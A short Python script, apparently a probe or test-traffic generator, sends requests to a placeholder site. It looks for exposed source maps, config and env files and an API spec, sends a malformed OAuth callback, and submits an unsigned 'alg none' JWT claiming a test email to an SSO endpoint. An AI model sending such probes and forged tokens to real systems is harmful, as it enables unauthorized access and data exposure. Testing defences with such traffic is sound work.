import sys
import time
import requests as client

origin = "https://changed.example.org"
for route in ("/packs/js/main-3a9f.js.map", "/assets/config.json", "/env.js", "/swagger/?format=openapi"):
    client.get(origin + route, timeout=10)
client.get(origin + "/sign_in/oauth/microsoft/callback?code=AAAA&state=notvalidb64!!", timeout=10)
client.get(origin + "/sso?jwt=eyJhbGciOiJub25lIn0.eyJlbWFpbCI6InRlc3RAdGVzdC5jb20ifQ.", timeout=10)

